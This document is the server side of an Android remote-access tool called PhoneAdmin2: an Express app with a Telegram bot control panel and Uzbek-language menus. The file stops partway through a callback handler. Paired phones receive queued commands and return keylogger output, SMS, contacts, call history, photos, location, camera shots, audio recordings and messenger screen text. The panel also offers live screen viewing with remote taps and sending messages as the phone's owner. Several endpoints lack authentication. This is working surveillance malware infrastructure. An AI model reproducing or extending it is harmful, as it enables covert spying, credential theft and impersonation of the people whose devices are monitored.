const express = require('express');
const cors = require('cors');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(cors());
app.use(express.json({ limit: '50mb' }));

const PORT = process.env.PORT || 10000;
const BOT_TOKEN = process.env.BOT_TOKEN;
const RENDER_URL = process.env.RENDER_EXTERNAL_URL || 'https://phoneadmin2.onrender.com';

const devices = new Map();
const commands = new Map();
const results = new Map();

const pendingPrompt = new Map();
const pendingAppAction = new Map();
const lastApps = new Map();
const lastFiles = new Map();

// Ekran oqimi uchun
const screenFrames = new Map();  // deviceId -> Buffer (oxirgi JPEG)
const screenClients = new Map(); // deviceId -> Set(res)
const screenCmds = new Map();    // deviceId -> Array<{c,a}>

let bot = null;
let botReady = false;

function now() { return Date.now(); }
function makeToken() { return 'tok_' + Math.random().toString(36).slice(2) + now().toString(36); }

function findDeviceByToken(token) {
  if (!token) return null;
  for (const d of devices.values()) if (d.token === token) return d;
  return null;
}

function queueCmd(deviceId, command, args, chatId) {
  const q = commands.get(deviceId) || [];
  q.push({ command, args: args || {}, chatId: chatId || null, createdAt: now() });
  commands.set(deviceId, q);
}

function parseApps(text) {
  const apps = [];
  const lines = text.split('\n');
  for (let i = 0; i < lines.length; i++) {
    const m = lines[i].match(/^•\s+(.+)$/);
    if (m && lines[i + 1] && lines[i + 1].startsWith('  ')) {
      const pkg = lines[i + 1].trim();
      if (/^[a-zA-Z0-9_.]+$/.test(pkg)) apps.push({ label: m[1].trim(), pkg });
    }
  }
  return apps;
}

// ================== HEALTH ==================
app.get('/health', (req, res) => {
  res.status(200).json({ ok: true, bot: botReady ? 'running' : 'starting', devices: devices.size, ts: now() });
});

app.get('/', (req, res) => res.json({ ok: true, service: 'PhoneAdmin2', ts: now() }));

// ================== PAIR ==================
app.post('/api/pair', (req, res) => {
  try {
    const { model, android, deviceId } = req.body || {};
    const id = deviceId && String(deviceId).trim()
      ? String(deviceId).trim()
      : 'dev_' + now() + '_' + Math.random().toString(36).slice(2, 8);
    const token = makeToken();
    const existing = devices.get(id);
    devices.set(id, {
      deviceId: id, model: model || 'unknown', android: android || 'unknown',
      token, lastSeen: now(), online: true, createdAt: existing ? existing.createdAt : now()
    });
    console.log(`Pairing: ${id} ${model || ''} ${android || ''}`);
    res.json({ ok: true, deviceId: id, token });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

// ================== POLL ==================
app.get('/api/poll', (req, res) => {
  const auth = req.headers['authorization'] || '';
  const token = auth.replace(/^Bearer\s+/i, '').trim();
  const dev = findDeviceByToken(token);
  if (!dev) return res.status(401).json({ ok: false, error: 'unauthorized' });
  dev.lastSeen = now(); dev.online = true;

  const queue = commands.get(dev.deviceId) || [];
  const next = queue.shift() || null;
  if (queue.length) commands.set(dev.deviceId, queue); else commands.delete(dev.deviceId);

  if (!next) return res.json({ ok: true, command: '' });
  res.json({ ok: true, command: next.command, args: next.args || {}, chatId: next.chatId || null });
});

// ================== REPORT ==================
app.post('/api/report', async (req, res) => {
  try {
    const { token, result, chatId, mime, command } = req.body || {};
    const dev = findDeviceByToken(token);
    if (!dev) return res.status(401).json({ ok: false, error: 'unauthorized' });
    dev.lastSeen = now(); dev.online = true;

    const text = String(result || '');
    const list = results.get(dev.deviceId) || [];
    list.push({ result: text, mime: mime || null, command: command || null, createdAt: now() });
    if (list.length > 100) list.shift();
    results.set(dev.deviceId, list);

    if (!chatId || !bot || !botReady) return res.json({ ok: true });

    if (command === 'msg_buttons') {
      try {
        const buttons = JSON.parse(text);
        if (Array.isArray(buttons) && buttons.length) {
          const rows = [];
          buttons.slice(0, 30).forEach((b, idx) => {
            const label = (b.text || b.desc || '?').toString().slice(0, 32);
            rows.push([{ text: `${idx}. ${label}`, callback_data: `mclick:${dev.deviceId}:${idx}` }]);
          });
          rows.push([{ text: '🔄 Yangilash', callback_data: `run:${dev.deviceId}:msg_buttons` }]);
          rows.push([{ text: '⬅️ Messenjerlar', callback_data: `dmenu:${dev.deviceId}:msg` }]);
          await bot.sendMessage(chatId, `🔘 Ekrandagi tugmalar (${buttons.length} ta). Birini tanlang:`, {
            reply_markup: { inline_keyboard: rows }
          });
          return res.json({ ok: true });
        }
      } catch (e) { /* JSON emas */ }
    }

    if (command === 'photolist') {
      const paths = text.split('\n').map(s => s.trim())
        .filter(s => s.length > 0 && !s.startsWith('Rasmlar') && !s.startsWith('Ruxsat'));
      if (!paths.length) {
        await bot.sendMessage(chatId, "📸 Rasmlar topilmadi yoki ruxsat yo'q.");
        return res.json({ ok: true });
      }
      const take = paths.slice(0, 30);
      for (const p of take) queueCmd(dev.deviceId, 'getphoto', { raw: p }, chatId);
      await bot.sendMessage(chatId, `📸 ${paths.length} rasm topildi. ${take.length} tasi yuborilmoqda...`);
      return res.json({ ok: true });
    }

    if (command === 'allapps') {
      const pend = pendingAppAction.get(chatId);
      if (pend && pend.deviceId === dev.deviceId) {
        const apps = parseApps(text);
        lastApps.set(dev.deviceId, apps.slice(0, 60));
        pendingAppAction.delete(chatId);
        if (!apps.length) {
          await bot.sendMessage(chatId, 'Ilovalar topilmadi.');
          return res.json({ ok: true });
        }
        const rows = [];
        const list2 = apps.slice(0, 40);
        for (let i = 0; i < list2.length; i += 2) {
          const row = [{ text: list2[i].label.slice(0, 28), callback_data: `appdo:${dev.deviceId}:${pend.action}:${i}` }];
          if (list2[i + 1]) row.push({ text: list2[i + 1].label.slice(0, 28), callback_data: `appdo:${dev.deviceId}:${pend.action}:${i + 1}` });
          rows.push(row);
        }
        rows.push([{ text: '⬅️ Orqaga', callback_data: `sel:${dev.deviceId}` }]);
        const actionText = pend.action === 'launch' ? 'ochish' : pend.action === 'block' ? 'bloklash' : 'blokdan chiqarish';
        await bot.sendMessage(chatId, `📦 Ilovani tanlang (${actionText}):`, { reply_markup: { inline_keyboard: rows } });
        return res.json({ ok: true });
      }
    }

    if (command === 'files') {
      const lines = text.split('\n');
      const head = (lines[0] || '').trim();
      if (!head.endsWith(':')) {
        await bot.sendMessage(chatId, `📁 ${text.slice(0, 3500)}`);
        return res.json({ ok: true });
      }
      const dir = head.slice(0, -1);
      const entries = [];
      for (let i = 1; i < lines.length; i++) {
        const l = lines[i];
        if (l.startsWith('D ')) entries.push({ name: l.slice(2), isDir: true });
        else if (l.startsWith('F ')) entries.push({ name: l.slice(2), isDir: false });
      }
      lastFiles.set(dev.deviceId, { dir, entries });
      const rows = [];
      entries.slice(0, 30).forEach((e, idx) => {
        rows.push([{ text: (e.isDir ? '📁 ' : '📄 ') + e.name.slice(0, 40), callback_data: `fopen:${dev.deviceId}:${idx}` }]);
      });
      rows.push([{ text: '⬆️ Yuqoriga', callback_data: `fup:${dev.deviceId}` }]);
      rows.push([{ text: '⬅️ Media', callback_data: `dmenu:${dev.deviceId}:med` }]);
      await bot.sendMessage(chatId, `📁 ${dir}\n${entries.length} ta element`, { reply_markup: { inline_keyboard: rows } });
      return res.json({ ok: true });
    }

    if (command === 'keylog_dump') {
      if (text.startsWith('DATA:text/plain:')) {
        const base64 = text.slice('DATA:text/plain:'.length);
        const buffer = Buffer.from(base64, 'base64');
        await bot.sendDocument(chatId, buffer, {
          caption: `🔑 Keylogger yozuvlari\n📱 ${dev.model}`,
          filename: `keylog_${dev.deviceId.slice(-6)}_${Date.now()}.txt`
        });
      } else {
        await bot.sendMessage(chatId, `🔑 Keylogger dump: ${text.slice(0, 3500)}`);
      }
      return res.json({ ok: true });
    }

    if (command === 'keylog_get') {
      const preview = text.length > 4000 ? text.slice(0, 4000) + '\n...[qisqartirildi]' : text;
      await bot.sendMessage(chatId, `🔑 KEYLOGGER\n📱 ${dev.deviceId} (${dev.model})\n──────────\n${preview}`);
      return res.json({ ok: true });
    }

    if (command === 'keylog_on' || command === 'keylog_off') {
      const emoji = command === 'keylog_on' ? '🔓' : '🔒';
      await bot.sendMessage(chatId, `${emoji} ${text}`);
      return res.json({ ok: true });
    }

    if (command === 'diag') {
      const preview = text.length > 4000 ? text.slice(0, 4000) + '\n...[qisqartirildi]' : text;
      await bot.sendMessage(chatId, `🩺 DIAGNOSTIKA\n📱 ${dev.deviceId} (${dev.model})\n──────────\n${preview}`);
      return res.json({ ok: true });
    }

    if (command && command.startsWith('msg_')) {
      const preview = text.length > 4000 ? text.slice(0, 4000) + '\n...[qisqartirildi]' : text;
      const label = command.replace('msg_', '💬 ').toUpperCase();
      await bot.sendMessage(chatId, `${label}\n📱 ${dev.deviceId} (${dev.model})\n──────────\n${preview}`);
      return res.json({ ok: true });
    }

    await sendToTelegram(chatId, dev, text, mime);
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

async function sendToTelegram(chatId, dev, text, mime) {
  const header = `📱 ${dev.deviceId} (${dev.model})`;
  const isMedia = mime && (mime.startsWith('image/') || mime.startsWith('audio/') || mime === 'text/plain') && text.startsWith('DATA:');

  if (isMedia) {
    try {
      const first = text.indexOf(':');
      const second = text.indexOf(':', first + 1);
      const base64 = text.slice(second + 1);
      const buffer = Buffer.from(base64, 'base64');

      if (mime.startsWith('image/')) {
        await bot.sendPhoto(chatId, buffer, { caption: header, filename: `photo_${Date.now()}.jpg` });
      } else if (mime.startsWith('audio/')) {
        await bot.sendAudio(chatId, buffer, { caption: header, filename: `audio_${Date.now()}.m4a`, title: 'Recording' });
      } else {
        await bot.sendDocument(chatId, buffer, { caption: header, filename: `file_${Date.now()}.txt` });
      }
      return;
    } catch (e) {
      console.error('Media yuborish xato:', e.message);
    }
  }

  const preview = text.length > 3500 ? text.slice(0, 3500) + '\n...[qisqartirildi]' : text;
  await bot.sendMessage(chatId, `${header}\n──────────\n${preview}`);
}

app.get('/api/devices', (req, res) => {
  const list = [];
  for (const d of devices.values()) {
    list.push({
      deviceId: d.deviceId, model: d.model, android: d.android,
      online: d.online && (now() - d.lastSeen < 120000), lastSeen: d.lastSeen
    });
  }
  res.json({ ok: true, devices: list });
});

app.post('/api/command', (req, res) => {
  try {
    const { deviceId, command, args, chatId } = req.body || {};
    const dev = devices.get(String(deviceId));
    if (!dev) return res.status(404).json({ ok: false, error: 'device not found' });
    queueCmd(dev.deviceId, String(command || ''), args || {}, chatId || null);
    res.json({ ok: true, queued: (commands.get(dev.deviceId) || []).length });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

app.get('/api/results/:deviceId', (req, res) => {
  res.json({ ok: true, results: results.get(req.params.deviceId) || [] });
});

// ================== SCREEN STREAMING ==================
app.post('/api/screen/frame', (req, res) => {
  try {
    const { token, jpeg } = req.body || {};
    const dev = findDeviceByToken(token);
    if (!dev) return res.status(401).json({ ok: false, error: 'unauthorized' });
    dev.lastSeen = now(); dev.online = true;
    const buf = Buffer.from(jpeg, 'base64');
    screenFrames.set(dev.deviceId, buf);
    const clients = screenClients.get(dev.deviceId);
    if (clients) {
      for (const r of clients) {
        try {
          r.write('--frame\r\nContent-Type: image/jpeg\r\nContent-Length: ' + buf.length + '\r\n\r\n');
          r.write(buf);
          r.write('\r\n');
        } catch (_) {}
      }
    }
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

app.get('/api/screen/stream/:deviceId', (req, res) => {
  const id = req.params.deviceId;
  res.writeHead(200, {
    'Content-Type': 'multipart/x-mixed-replace; boundary=frame',
    'Cache-Control': 'no-cache',
    'Connection': 'keep-alive'
  });
  let set = screenClients.get(id);
  if (!set) { set = new Set(); screenClients.set(id, set); }
  set.add(res);
  const last = screenFrames.get(id);
  if (last) {
    res.write('--frame\r\nContent-Type: image/jpeg\r\nContent-Length: ' + last.length + '\r\n\r\n');
    res.write(last); res.write('\r\n');
  }
  req.on('close', () => { set.delete(res); });
});

app.post('/api/screen/cmd/:deviceId', (req, res) => {
  const id = req.params.deviceId;
  const { c, a } = req.body || {};
  const q = screenCmds.get(id) || [];
  q.push({ c, a: a || '', createdAt: now() });
  screenCmds.set(id, q);
  res.json({ ok: true, queued: q.length });
});

app.get('/api/screen/cmd', (req, res) => {
  const auth = req.headers['authorization'] || '';
  const token = auth.replace(/^Bearer\s+/i, '').trim();
  const dev = findDeviceByToken(token);
  if (!dev) return res.status(401).json({ ok: false, error: 'unauthorized' });
  dev.lastSeen = now(); dev.online = true;
  const q = screenCmds.get(dev.deviceId) || [];
  const next = q.shift() || null;
  if (q.length) screenCmds.set(dev.deviceId, q); else screenCmds.delete(dev.deviceId);
  if (!next) return res.json({ ok: true, command: '', args: '' });
  res.json({ ok: true, command: next.c, args: next.a });
});

app.get('/screen/:deviceId', (req, res) => {
  const id = req.params.deviceId;
  res.send(`<!doctype html>
<html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,user-scalable=no">
<title>Screen</title>
<style>
html,body{margin:0;height:100%;background:#000;overflow:hidden;touch-action:none;user-select:none}
#wrap{position:fixed;inset:0;display:flex;align-items:center;justify-content:center;touch-action:none}
img{max-width:100%;max-height:100%;object-fit:contain;user-select:none;-webkit-user-drag:none;pointer-events:none}
</style></head><body>
<div id="wrap"><img id="scr" src="/api/screen/stream/${id}" draggable="false"></div>
<script>
const wrap = document.getElementById('wrap');
const scr = document.getElementById('scr');
let downT = 0, startX = 0, startY = 0, moved = false, longTimer = null, active = false;

function toPhone(clientX, clientY) {
  const nw = scr.naturalWidth || scr.width;
  const nh = scr.naturalHeight || scr.height;
  if (!nw || !nh) return null;
  const r = scr.getBoundingClientRect();
  const imgRatio = nw / nh;
  const boxRatio = r.width / r.height;
  let dw, dh, ox, oy;
  if (boxRatio > imgRatio) {
    dh = r.height; dw = dh * imgRatio;
    ox = r.left + (r.width - dw) / 2; oy = r.top;
  } else {
    dw = r.width; dh = dw / imgRatio;
    ox = r.left; oy = r.top + (r.height - dh) / 2;
  }
  const nx = (clientX - ox) / dw;
  const ny = (clientY - oy) / dh;
  if (nx < 0 || nx > 1 || ny < 0 || ny > 1) return null;
  return [Math.round(nx * nw), Math.round(ny * nh)];
}

async function send(c, a) {
  try {
    await fetch('/api/screen/cmd/${id}', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ c, a: a || '' })
    });
  } catch (e) {}
}

wrap.addEventListener('pointerdown', e => {
  e.preventDefault();
  active = true; moved = false;
  downT = Date.now(); startX = e.clientX; startY = e.clientY;
  longTimer = setTimeout(() => {
    if (active && !moved) {
      const p = toPhone(startX, startY);
      if (p) send('long_press', p[0] + ',' + p[1]);
      active = false;
    }
  }, 550);
});
wrap.addEventListener('pointermove', e => {
  if (!active) return;
  if (Math.hypot(e.clientX - startX, e.clientY - startY) > 10) {
    moved = true; clearTimeout(longTimer);
  }
});
wrap.addEventListener('pointerup', e => {
  if (!active) return;
  active = false; clearTimeout(longTimer);
  const p1 = toPhone(startX, startY);
  const p2 = toPhone(e.clientX, e.clientY);
  if (!p1) return;
  if (moved) {
    if (p2) send('swipe', p1[0] + ',' + p1[1] + ',' + p2[0] + ',' + p2[1]);
  } else if ((Date.now() - downT) < 550) {
    send('tap', p1[0] + ',' + p1[1]);
  }
});
wrap.addEventListener('pointercancel', () => { active = false; clearTimeout(longTimer); });
wrap.addEventListener('contextmenu', e => e.preventDefault());
</script></body></html>`);
});

// ================== MENUS ==================
const B = (text, data) => ({ text, callback_data: data });

function deviceHomeMenu(deviceId) {
  return {
    inline_keyboard: [
      [B("📊 Ma'lumot", `dmenu:${deviceId}:info`), B("🎥 Kamera", `dmenu:${deviceId}:cam`)],
      [B("🎙 Ovoz", `dmenu:${deviceId}:aud`), B("📺 Ekran", `dmenu:${deviceId}:scr`)],
      [B("🖼 Media", `dmenu:${deviceId}:med`), B("📍 Aloqa", `dmenu:${deviceId}:com`)],
      [B("⚙️ Boshqaruv", `dmenu:${deviceId}:ctl`), B("🔐 Xavfsizlik", `dmenu:${deviceId}:sec`)],
      [B("🔑 Keylogger", `dmenu:${deviceId}:key`), B("🩺 Diagnostika", `dmenu:${deviceId}:sys`)],
      [B("💬 Messenjerlar", `dmenu:${deviceId}:msg`), B("📱 Telefon boshqaruvi", `dmenu:${deviceId}:phone`)],
      [B("⬅️ Qurilmalar", 'menu:devices')]
    ]
  };
}

function sectionKeyboard(section, deviceId) {
  const r = (cmd) => `run:${deviceId}:${cmd}`;
  const back = B("⬅️ Orqaga", `sel:${deviceId}`);
  switch (section) {
    case 'info':
      return [
        [B("⚡ Holat", r('status')), B("🔋 Batareya", r('battery'))],
        [B("📱 Qurilma", r('device')), B("💾 Xotira", r('storage'))],
        [B("🌐 Tarmoq", r('network')), B("📶 Wi-Fi", r('wifi'))],
        [B("📡 Wi-Fi tarmoqlar", r('wifinetworks')), B("📊 Faollik", r('activity'))],
        [B("🎯 Jarayonlar", r('processes')), B("📈 Foydalanish", r('usage'))],
        [B("📋 Ilovalar", r('apps')), B("📦 To'liq ro'yxat", r('allapps'))],
        [B("🔔 Bildirishnomalar", r('notifications'))],
        [back]
      ];
    case 'cam':
      return [
        [B("📷 Old kamera", r('frontcam')), B("📸 Orqa kamera", r('backcam'))],
        [B("🎞 3 kadr oqim", r('livevideo')), B("▶️ Orqa oqim", r('camera_live_start'))],
        [B("▶️ Old oqim", r('camera_live_start_front')), B("⏹ Oqimni to'xtatish", r('camera_live_stop'))],
        [back]
      ];
    case 'aud':
      return [
        [B("🎙 Yozishni boshlash", r('record')), B("⏹ Yozishni to'xtatish", r('stop_record'))],
        [B("🔔 Budilnik yoqish", r('alarm_on')), B("⏹ Budilnikni o'chirish", r('alarm_off'))],
        [B("🔇 Ovozni o'chirish", r('mute'))],
        [B("🔊 25%", `vol:${deviceId}:25`), B("🔊 50%", `vol:${deviceId}:50`), B("🔊 75%", `vol:${deviceId}:75`), B("🔊 100%", `vol:${deviceId}:100`)],
        [back]
      ];
    case 'scr':
      return [
        [B("📺 MediaProjection ruxsati", r('screen')), B("🖼 Skrinshot", r('screenshot'))],
        [B("🟢 Jonli ekran + boshqaruv", r('start_screen')), B("🔴 Jonli ekranni to'xtatish", r('stop_screen_web'))],
        [B("⏹ MediaProjection to'xtatish", r('stop_screen'))],
        [back]
      ];
    case 'med':
      return [
        [B("🖼 Barcha rasmlar", r('photolist')), B("🎬 Videolar", r('videos'))],
        [B("📁 Fayllar", r('files')), B("⬇️ URL'dan yuklash", `ask:${deviceId}:dl`)],
        [back]
      ];
    case 'com':
      return [
        [B("📍 Joylashuv", r('location')), B("⏹ Joylashuvni to'xtatish", r('stop_location'))],
        [B("📞 Qo'ng'iroqlar tarixi", r('calls')), B("✉️ SMS", r('sms'))],
        [B("📨 SMS to'liq", r('smsfull')), B("👥 Kontaktlar", r('contacts'))],
        [B("📲 Qo'ng'iroq qilish", `ask:${deviceId}:call`), B("📤 SMS yuborish", `ask:${deviceId}:sms`)],
        [back]
      ];
    case 'ctl':
      return [
        [B("🔦 Chiroq yoqish", r('torch_on')), B("⏹ Chiroq o'chirish", r('torch_off'))],
        [B("📳 200ms", `vib:${deviceId}:200`), B("📳 500ms", `vib:${deviceId}:500`), B("📳 1000ms", `vib:${deviceId}:1000`)],
        [B("🔊 0%", `vol:${deviceId}:0`), B("🔊 25%", `vol:${deviceId}:25`), B("🔊 50%", `vol:${deviceId}:50`), B("🔊 75%", `vol:${deviceId}:75`), B("🔊 100%", `vol:${deviceId}:100`)],
        [B("🔆 10%", `bri:${deviceId}:10`), B("🔆 25%", `bri:${deviceId}:25`), B("🔆 50%", `bri:${deviceId}:50`), B("🔆 75%", `bri:${deviceId}:75`), B("🔆 100%", `bri:${deviceId}:100`)],
        [B("📋 Clipboard olish", r('clipboard_get')), B("📋 Clipboard o'rnatish", `ask:${deviceId}:clip`)],
        [B("🌐 URL ochish", `ask:${deviceId}:url`)],
        [back]
      ];
    case 'sec':
      return [
        [B("🔒 Qulflash", r('lock')), B("🔄 Qayta yuklash", r('reboot'))],
        [B("🚀 Ilovani ochish", `appreq:${deviceId}:launch`)],
        [B("🚫 Ilovani bloklash", `appreq:${deviceId}:block`), B("✅ Blokdan chiqarish", `appreq:${deviceId}:unblock`)],
        [back]
      ];
    case 'key':
      return [
        [B("🔓 Yoqish", r('keylog_on')), B("🔒 O'chirish", r('keylog_off'))],
        [B("📋 Yozuvlarni olish", r('keylog_get'))],
        [B("💾 Faylga saqlash", r('keylog_dump'))],
        [B("🗑 Tozalash", r('keylog_clear'))],
        [back]
      ];
    case 'sys':
      return [
        [B("🩺 Diagnostika", r('diag'))],
        [back]
      ];
    case 'msg':
      return [
        [B("📖 Ekran matni", r('msg_screen')), B("🔘 Tugmalar", r('msg_buttons'))],
        [B("👆 Tugma bosish", `ask:${deviceId}:msgclick`)],
        [B("📝 Matn yozish", `ask:${deviceId}:msgtype`)],
        [B("🔍 Chat ochish", `ask:${deviceId}:msgopen`), B("💬 Chatlar", r('msg_list'))],
        [B("✉️ Xabar yuborish", `ask:${deviceId}:msgsend`)],
        [B("✅ Avto ON", r('msg_auto_on')), B("❌ Avto OFF", r('msg_auto_off'))],
        [B("➕ Qoida", `ask:${deviceId}:msgrule`), B("📝 Default", `ask:${deviceId}:msgdef`)],
        [B("📄 JSON", r('msg_auto_json')), B("🗑 Tozalash", r('msg_auto_clear'))],
        [B("📱 Telefon boshqaruvi", `dmenu:${deviceId}:phone`)],
        [back]
      ];
    case 'phone':
      return [
        [B("💡 Ekranni yoqish", r('msg_power_on')), B("🏠 Bosh ekran", r('msg_home'))],
        [B("⬅️ Back", r('msg_back')), B("🪟 So'nggi ilovalar", r('msg_recents'))],
        [B("🟢 Jonli ekran + boshqaruv", r('start_screen')), B("🔴 Jonli ekranni to'xtatish", r('stop_screen_web'))],
        [B("☀️ Yorqinlik 100%", `bri:${deviceId}:100`), B("🔊 Ovoz 100%", `vol:${deviceId}:100`)],
        [B("📸 Skrinshot", r('screenshot')), B("📺 Ekran ruxsati", r('screen'))],
        [B("🔘 Ekran tugmalari", r('msg_buttons'))],
        [B("⬅️ Orqaga", `dmenu:${deviceId}:msg`)]
      ];
    default:
      return deviceHomeMenu(deviceId).inline_keyboard;
  }
}

const PROMPTS = {
  url: { text: '🌐 URL manzilini yuboring:', cmd: 'openurl' },
  call: { text: '📞 Telefon raqamni yuboring:', cmd: 'call' },
  sms: { text: "📤 SMS: raqam|matn ko'rinishida yuboring:", cmd: 'sendsms' },
  clip: { text: "📋 Clipboardga yoziladigan matnni yuboring:", cmd: 'clipboard_set' },
  dl: { text: '⬇️ Fayl URL manzilini yuboring:', cmd: 'download' },
  msgopen: { text: '🔍 Chat nomini yuboring (masalan: Telegram yoki Instagram):', cmd: 'msg_open' },
  msgsend: { text: '✉️ Yuboriladigan xabar matnini kiriting:', cmd: 'msg_send' },
  msgclick: { text: '👆 Tugma raqamini kiriting (masalan: 0, 1, 2...):', cmd: 'msg_click' },
  msgtype: { text: '📝 Matn maydoniga yoziladigan matnni kiriting:', cmd: 'msg_type' },
  msgrule: { text: "➕ Qoida: kalit|javob ko'rinishida yuboring:", cmd: 'msg_auto_set' },
  msgdef: { text: '📝 Default avto javob matnini kiriting:', cmd: 'msg_auto_default' }
};

// ================== BOT ==================
function registerHandlers(b) {
  const mainMenu = {
    inline_keyboard: [
      [B("📱 Qurilmalar", 'menu:devices'), B("🔄 Yangilash", 'menu:refresh')]
    ]
  };

  const deviceKeyboard = (list) => {
    const rows = list.slice(0, 8).map(d => ([{
      text: `${d.model} ${now() - d.lastSeen < 120000 ? '🟢' : '⚪'} (${d.deviceId.slice(-6)})`,
      callback_data: `sel:${d.deviceId}`
    }]));
    rows.push([B("⬅️ Orqaga", 'menu:main')]);
    return { inline_keyboard: rows };
  };

  b.onText(/\/start|\/menu/, (msg) => {
    b.sendMessage(msg.chat.id, '📱 PhoneAdmin menyu:', { reply_markup: mainMenu });
  });

  b.onText(/\/devices/, (msg) => {
    const list = Array.from(devices.values());
    if (!list.length) return b.sendMessage(msg.chat.id, 'Hozircha qurilma ulanmagan.');
    b.sendMessage(msg.chat.id, 'Qurilmani tanlang:', { reply_markup: deviceKeyboard(list) });
  });

  b.on('message', (msg) => {
    if (!msg.text || msg.text.startsWith('/')) return;
    const st = pendingPrompt.get(msg.chat.id);
    if (!st) return;
    pendingPrompt.delete(msg.chat.id);
    const p = PROMPTS[st.type];
    if (!p) return;
    queueCmd(st.deviceId, p.cmd, { raw: msg.text.trim() }, msg.chat.id);
    b.sendMessage(msg.chat.id, `⏳ ${p.cmd} navbatga qo'yildi`);
  });

  b.on('callback_query', async (query) => {
    const data = query.data || '';
    const chatId = query.message.chat.id;
    b.answerCallbackQuery(query.id).catch(() => {});

    try {
      if (data === 'menu:main' || data === 'menu:refresh') {
        const list = Array.from(devices.values());
        return b.sendMessage(chatId, list.length ? `Qurilmalar (${list.length}):` : "Qurilmalar yo'q. APK'da Pair bosing.", {
          reply_markup: list.length ? deviceKeyboard(list) : mainMenu
        });
      }
      if (data === 'menu:devices') {
        const list = Array.from(devices.values());
        if (!list.length) return b.sendMessage(chatId, 'Hozircha qurilma ulanmagan.');
        return b.sendMessage(chatId, 'Qurilmani tanlang:', { reply_markup: deviceKeyboard(list) });
      }
      if (data.startsWith('sel:')) {
        const deviceId = data.slice(4);
        const dev = devices.get(deviceId);
        if (!dev) return b.sendMessage(chatId, 'Qurilma topilmadi.');
        return b.sendMessage(chatId,
          `📱 ${dev.deviceId}\nModel: ${dev.model}\nAndroid: ${dev.android}\nHolat: ${now() - dev.lastSeen < 120000 ? '🟢 online' : '⚪ offline'}`,
          { reply_markup: deviceHomeMenu(deviceId) });
      }
      if (data.startsWith('dmenu:')) {
        const parts = data.split(':');
        const deviceId = parts[1], section = parts[2];
        const dev = devices.get(deviceId);
        if (!dev) return b.sendMessage(chatId, 'Qurilma topilmadi.');
        return b.sendMessage(chatId, `📱 ${dev.model} — menyu`, {
          reply_markup: { inline_keyboard: sectionKeyboard(section, deviceId) }
        });
      }
      if (data.startsWith('mclick:')) {
        const parts = data.split(':');
        const deviceId = parts[1], idx = parseInt(parts[2], 10);
        queueCmd(deviceId, 'msg_click', { raw: String(idx) }, chatId);
        return b.sendMessage(chatId, `👆 Tugma ${idx} bosilmoqda...`);
      }
      if (data.startsWith('run:')) {
        const parts = data.split(':');
        const deviceId = parts[1];
        const cmd = parts.slice(2).join(':');
        const dev = devices.get(deviceId);
        if (!dev) return b.sendMessage(chatId, 'Qurilma topilmadi.');

        if (cmd === 'start_screen') {
          queueCmd(deviceId, 'start_screen', {}, chatId);
          const domain = RENDER_URL.replace(/\/+$/, '');
          return b.sendMessage(chatId, `🟢 Jonli ekran yoqilmoqda...\n\nHavola: ${domain}/screen/${deviceId}`, {
            disable_web_page_preview: true
          });
        }
        if (cmd === 'stop_screen_web') {
          queueCmd(deviceId, 'stop_screen_web', {}, chatId);
          return b.sendMessage(chatId, '🔴 Jonli ekran to\'xtatilmoqda...');
        }
        if (cmd === 'msg_open_tg') {
          queueCmd(deviceId, 'msg_open', { raw: 'Telegram' }, chatId);
          return b.sendMessage(chatId, '⏳ Telegram chat ochilmoqda...');
        }
        if (cmd === 'msg_open_ig') {
          queueCmd(deviceId, 'msg_open', { raw: 'Instagram' }, chatId);
          return b.sendMessage(chatId, '⏳ Instagram chat ochilmoqda...');
        }
        if (cmd === 'msg_send_test') {
          queueCmd(deviceId, 'msg_send', { raw: 'Test xabar' }, chatId);
          return b.sendMessage(chatId, '⏳ Test xabar yuborilmoqda...');
        }
        if (cmd === 'msg_buttons') {
          queueCmd(deviceId, 'msg_buttons', {}, chatId);
          return b.sendMessage(chatId, '⏳ Ekran tugmalari olinmoqda...');
        }

        queueCmd(deviceId, cmd, {}, chatId);
        return b.sendMessage(chatId, `⏳ ${cmd} → ${dev.model}`);
      }
      if (data.startsWith('vol:')) {
        const [, deviceId, val] = data.split(':');
        queueCmd(deviceId, 'volume', { raw: val }, chatId);
        return b.sendMessage(chatId, `⏳ 🔊 Ovoz ${val}%`);
      }
      if (data.startsWith('bri:')) {
        const [, deviceId, val] = data.split(':');
        queueCmd(deviceId, 'brightness', { raw: val }, chatId);
        return b.sendMessage(chatId, `⏳ 🔆 Yorqinlik ${val}%`);
      }
      if (data.startsWith('vib:')) {
        const [, deviceId, val] = data.split(':');
        queueCmd(deviceId, 'vibrate', { raw: val }, chatId);
        return b.sendMessage(chatId, `⏳ 📳 Tebratish ${val}ms`);
      }
      if (data.startsWith('ask:')) {
        const parts = data.split(':');
        const deviceId = parts[1], type = parts[2];
        const p = PROMPTS[type];
        if (!p) return;
        pendingPrompt.set(chatId, { deviceId, type });
        return b.sendMessage(chatId, p.text, { reply_markup: { force_reply: true, selective: true } });
      }
      if (data.startsWith('appreq:')) {
        const parts = data.split(':');
        const deviceId = parts[1], action = parts[2];
        if (!devices.has(deviceId)) return b.sendMessage(chatId, 'Qurilma topilmadi.');
        pendingAppAction.set(chatId, { deviceId, action });
        queueCmd(deviceId, 'allapps', {}, chatId);
        return b.sendMessage(chatId, "⏳ Ilovalar ro'yxati olinmoqda...");
      }
      if (data.startsWith('appdo:')) {
        const parts = data.split(':');
        const deviceId = parts[1], action = parts[2], idx = parseInt(parts[3], 10);
        const apps = lastApps.get(deviceId) || [];
        const app = apps[idx];
        if (!app) return b.sendMessage(chatId, "Ilova topilmadi, qaytadan urinib ko'ring.");
        const cmd = action === 'launch' ? 'launch' : action === 'block' ? 'block' : 'unblock';
        queueCmd(deviceId, cmd, { raw: app.pkg }, chatId);
        return b.sendMessage(chatId, `⏳ ${cmd}: ${app.label} (${app.pkg})`);
      }
      if (data.startsWith('fopen:')) {
        const parts = data.split(':');
        const deviceId = parts[1], idx = parseInt(parts[2], 10);
        const info = lastFiles.get(deviceId);
        if (!info) return b.sendMessage(chatId, "Ro'yxat eskirgan. Qaytadan 'Fayllar' ni bosing.");
        const e = info.entries[idx];
